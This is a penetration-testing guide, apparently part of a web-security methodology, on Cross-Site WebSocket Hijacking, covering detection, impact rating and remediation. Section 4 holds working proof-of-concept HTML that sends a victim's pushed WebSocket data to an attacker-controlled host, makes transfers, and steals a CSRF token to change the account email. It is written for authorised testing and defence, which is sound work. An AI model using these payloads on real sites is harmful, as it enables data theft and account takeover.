# Cross-Site WebSocket Hijacking (CSWSH)

CSWSH is a **CSRF on the WebSocket handshake**. If the handshake authenticates with
**ambient cookies** and the server does **not** validate `Origin` (or validates it loosely)
and carries **no CSRF token/nonce**, an attacker's page on any origin can open a WebSocket
to the target that the server treats as the **victim's authenticated session**. Because WS
is **full-duplex**, the attacker can both **read** server-pushed data and **send** messages
— strictly more powerful than classic (write-only) CSRF.

Foundation: PortSwigger CSWSH, Christian Schneider's canonical writeup, OWASP WebSocket
Cheat Sheet.

---

## 1. The three preconditions (all must hold)

1. **Cookie-based (ambient) auth on the handshake.** The Upgrade GET is authenticated by a
   cookie the browser sends automatically. (Token-in-custom-header auth is immune because
   the browser WS API can't set custom handshake headers.)
2. **No / weak `Origin` validation.** Server doesn't check `Origin`, or checks it in a
   bypassable way (`05` origin bypasses: missing, null, reflected, substring, suffix,
   regex, dev-mode, trusted-proxy).
3. **No unpredictable CSRF token / nonce in the handshake.** Nothing the attacker's page
   can't predict or forge gates the connection.

`⚑` `SameSite=Lax`/`Strict` on the session cookie **breaks** CSWSH for top-level/cross-site
navigations — a cross-site `new WebSocket()` is treated as a cross-site request and `Lax`
won't attach the cookie. CSWSH therefore thrives where cookies are `SameSite=None` (common
for embeddable/3rd-party widgets) or where `SameSite` is unset on an old browser, or where
auth isn't cookie-SameSite at all. Always confirm the cookie actually rides the cross-site
handshake.

---

## 2. Detecting a vulnerable handshake

1. In Burp's **WebSockets history** (proxy the app and use the live feature), find the
   `GET … Upgrade: websocket` handshake.
2. Inspect what authenticates it. **Cookie only, no token param, no nonce** → candidate.
   The `Sec-WebSocket-Key` is *not* a token (`01` §1).
3. **Replay the handshake with a changed `Origin`** (Burp WS handshake wizard →
   *clone/reconnect*, edit the handshake). Try:
   - remove `Origin` entirely,
   - `Origin: null`,
   - `Origin: https://attacker.example.net`,
   - `Origin: https://target.example.com.attacker.net` (suffix),
   - `Origin: https://attacker-target.example.com` (substring).
   If the socket still reaches `101` **and stays authenticated** (can read/write the
   victim's data), origin validation is bypassed for that case.
4. **Confirm end-to-end from a browser**: host the PoC (§4) on an unrelated origin, load it
   while logged into the target in the same browser, and see the authenticated data arrive
   at your exfil host. That proves a real victim-browser attack (not just a scriptable one).

`⚑` Burp's Repeater lets a *non-browser* client connect with any `Origin` — useful to probe
the server's check, but it does **not** by itself prove CSWSH (no ambient victim cookie
from a real browser). The browser PoC is the real proof.

---

## 3. What the attack buys you

- **Read (data theft)** — the payoff classic CSRF can't reach. Listen for frames the server
  pushes to the victim: chat history, account details, balances, notifications, and often
  **secrets** (CSRF tokens, API keys, JWTs) delivered over the socket. Exfiltrate to your
  host.
- **Write (actions)** — send messages that perform state-changing actions as the victim
  (post/transfer/invite/change-setting), *if* those actions are driven by client messages
  and not separately re-authorized.
- **Full ATO chain** — read a pushed CSRF token or the account email, then drive an email/
  password change (over WS or by using the leaked token on the HTTP path) → takeover (`06`).

---

## 4. Proof-of-concept

### 4a. Read-only (exfiltrate pushed data) ★
Host on an origin you control; victim must be logged into the target in the same browser.
```html
<!-- https://‹YOUR-HOST›/cswsh.html -->
<script>
  var ws = new WebSocket('wss://vulnerable.example.com/chat');
  ws.onopen = function(){ ws.send('READY'); };               // some apps push only after a hello
  ws.onmessage = function(e){                                 // every server frame → your log
    fetch('https://‹YOUR-HOST›/log?d=' + encodeURIComponent(e.data), {mode:'no-cors'});
  };
  ws.onerror = function(e){ fetch('https://‹YOUR-HOST›/err', {mode:'no-cors'}); };
</script>
```

### 4b. Read a specific secret, then exfiltrate (e.g. chat history / token)
```html
<script>
  var ws = new WebSocket('wss://vulnerable.example.com/chat');
  ws.onopen = function(){ ws.send(JSON.stringify({user:'READ'})); };  // app-specific "get history"
  ws.onmessage = function(e){
    new Image().src = 'https://‹YOUR-HOST›/x?m=' + encodeURIComponent(e.data);
  };
</script>
```

### 4c. Write (perform an action as the victim)
```html
<script>
  var ws = new WebSocket('wss://vulnerable.example.com/chat');
  ws.onopen = function(){
    ws.send(JSON.stringify({action:'transfer', to:'‹ATTACKER-ACCT›', amount:1000}));
  };
</script>
```

### 4d. Full two-way (send, read reply, escalate)
```html
<script>
  var ws = new WebSocket('wss://vulnerable.example.com/chat');
  var out = function(d){ fetch('https://‹YOUR-HOST›/log?d='+encodeURIComponent(d),{mode:'no-cors'}); };
  ws.onopen = function(){ ws.send(JSON.stringify({action:'getAccount'})); };
  ws.onmessage = function(e){
    out(e.data);
    try {                                               // lift a pushed CSRF token, then act
      var t = JSON.parse(e.data).csrf;
      if (t) ws.send(JSON.stringify({action:'setEmail', email:'attacker@evil.test', csrf:t}));
    } catch(_){}
  };
</script>
```

### 4e. Subprotocol-gated handshake
If the server only accepts a specific subprotocol, pass it as the 2nd arg (the browser sets
`Sec-WebSocket-Protocol`):
```js
var ws = new WebSocket('wss://vulnerable.example.com/chat', ['json']);
```

### 4f. Null-origin delivery (defeats some allowlists)
A **sandboxed iframe** without `allow-same-origin` makes its page send `Origin: null`. If the
server treats `null` as trusted (dev-mode, bad allowlist), host the PoC inside one:
```html
<iframe sandbox="allow-scripts" src="https://‹YOUR-HOST›/cswsh.html"></iframe>
```
(The inner page runs the §4a script; its handshake carries `Origin: null`.)

### 4g. Socket.IO CSWSH
Socket.IO first does an HTTP polling handshake, then upgrades. If that handshake is
cookie-auth + no origin/token check, the client connects cross-site just the same:
```html
<script src="https://cdn.socket.io/4.7.5/socket.io.min.js"></script>
<script>
  var s = io('wss://vulnerable.example.com', {withCredentials:true});
  s.onAny(function(ev, data){
    fetch('https://‹YOUR-HOST›/log?e='+ev+'&d='+encodeURIComponent(JSON.stringify(data)),{mode:'no-cors'});
  });
  s.on('connect', function(){ s.emit('getMessages'); });
</script>
```

---

## 5. Impact (what to claim)

| Capability demonstrated | Severity driver |
|-------------------------|-----------------|
| Read pushed PII / messages / balances | Sensitive data disclosure, cross-user |
| Read pushed CSRF token / API key / JWT | Enables HTTP-side ATO / further CSRF |
| Send privileged action (money, email, roles, invites) | CSRF-grade state change, two-way |
| Chain read-token → act → takeover | **Account takeover** |
| Victim is admin/support | Tenant-wide / privileged pivot |

State explicitly that the socket is **two-way** (read **and** write) — that's what makes it
worse than a classic CSRF and often bumps severity.

---

## 6. Remediation (for the report)

- **Validate `Origin`** on every handshake against an **exact allowlist** (no wildcards, no
  substring/suffix matching, treat `null`/missing as untrusted).
- Add an **unpredictable per-session CSRF token** to the handshake (query param or
  first-message) and verify it server-side.
- Set session cookies `SameSite=Lax`/`Strict` (defense in depth; not sufficient alone where
  `SameSite=None` is required).
- Prefer **not** authenticating the socket with the ambient web session — use a dedicated
  short-lived WS token minted for that purpose, validated server-side.
